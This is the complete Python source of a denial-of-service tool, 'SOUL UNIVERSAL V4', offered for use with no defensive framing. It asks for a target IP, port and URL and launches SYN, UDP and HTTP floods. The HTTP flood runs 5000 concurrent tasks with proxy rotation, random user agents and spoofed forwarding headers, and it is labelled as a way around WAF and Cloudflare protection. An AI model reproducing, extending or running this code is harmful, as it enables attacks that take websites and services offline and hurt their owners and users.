import asyncio, aiohttp, random, time, os, signal, sys, ssl, subprocess, threading
from fake_useragent import UserAgent

BANNER = """
███████╗ ██████╗ ██╗   ██╗██╗     ███████╗
██╔════╝██╔═══██╗██║   ██║██║     ██╔════╝
███████╗██║   ██║██║   ██║██║     ███████╗
╚════██║██║   ██║██║   ██║██║     ╚════██║
███████║╚██████╔╝╚██████╔╝███████╗███████║
╚══════╝ ╚═════╝  ╚═════╝ ╚══════╝╚══════╝
    SOUL UNIVERSAL V4 [2026 EDITION]
"""

running = True
ua = UserAgent()

def get_random_ip():
    return f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"

def load_proxies(filename="proxies.txt"):
    if os.path.exists(filename):
        with open(filename, 'r') as f:
            return [line.strip() for line in f if line.strip()]
    print("[!] proxies.txt not found. Running without proxies.")
    return []

def signal_handler(sig, frame):
    global running; print("\n[!] SAFE EXIT..."); running=False
    os.system("killall -9 soul_core python3 2>/dev/null"); sys.exit(0)
signal.signal(signal.SIGINT, signal_handler)

# C++ SYN FLOOD WRAPPER
def c_syn(ip, port, dur):
    subprocess.run(["./soul_core", ip, str(port), str(dur)])

# PYTHON UDP FLOOD
def py_udp(ip, port, dur):
    import socket; t=time.time(); sock=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
    data=random._urandom(1024*32)
    while running and time.time()-t<dur:
        try: sock.sendto(data,(ip,int(port)))
        except: pass
    sock.close()

# WAF/CLOUDFLARE BYPASS WITH PROXY ROTATION + TLS SPOOF
async def http_flood(session, url, duration, proxies):
    t=time.time(); paths=['/','/wp-login.php','/xmlrpc.php','/admin','/api/v1','/search?q=1']
    while running and time.time()-t<duration:
        try:
            tgt=url+random.choice(paths)
            proxy=random.choice(proxies) if proxies else None
            hdr={
                'User-Agent':ua.random,
                'X-Forwarded-For':get_random_ip(),
                'X-Real-IP':get_random_ip(),
                'Sec-Ch-Ua':'"Chromium";v="120", "Google Chrome";v="120"',
                'Sec-Fetch-Dest':'document',
                'Accept':'text/html,application/json',
                'Accept-Encoding':'gzip, deflate, br'
            }
            async with session.get(tgt,headers=hdr,proxy=proxy,timeout=aiohttp.ClientTimeout(total=1)): pass
        except: pass

# LIVE STATS
def show_stats(dur):
    stats={'start':time.time()}
    while running:
        el=max(1,time.time()-stats['start']); rem=max(0,int(dur-el))
        os.system('clear'); print(BANNER)
        print(f"  STATUS:[ACTIVE] REM:{rem}s")
        print(f"  C++ SYN | PY UDP | ASYNC HTTP + PROXY")
        print("  CTRL+C:SAFE EXIT"); print("="*50); time.sleep(1)

async def main():
    global running
    os.system('clear'); print(BANNER)
    print("[1] C++ SYN ONLY"); print("[2] PYTHON UDP ONLY")
    print("[3] HTTP WAF BYPASS + PROXY"); print("[4] FULL HYBRID (ALL)")
    ch=input("\nSelect: ")
    if ch=='5': sys.exit()
    
    ip=input("Target IP: ").strip(); port=input("Port: ").strip()
    url=input("Target URL: ").strip(); dur=int(input("Duration: "))
    proxies=load_proxies()
    
    print("[*] LAUNCHING 2026 EDITION...")
    print(f"[*] Loaded {len(proxies)} proxies")
    threading.Thread(target=show_stats,args=(dur,),daemon=True).start()
    
    # L4 ATTACKS
    if ch in ['1','4']: threading.Thread(target=c_syn,args=(ip,port,dur),daemon=True).start()
    if ch in ['2','4']: threading.Thread(target=py_udp,args=(ip,port,dur),daemon=True).start()
    
    # L7 ATTACK WITH PROXY
    if ch in ['3','4']:
        ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        conn=aiohttp.TCPConnector(limit=0,ssl=ctx,enable_cleanup_closed=True)
        async with aiohttp.ClientSession(connector=conn) as sess:
            tasks=[http_flood(sess,url,dur,proxies) for _ in range(5000)]
            await asyncio.gather(*tasks)
    
    print("\n[✓] COMPLETED.")

if __name__=="__main__": asyncio.run(main())
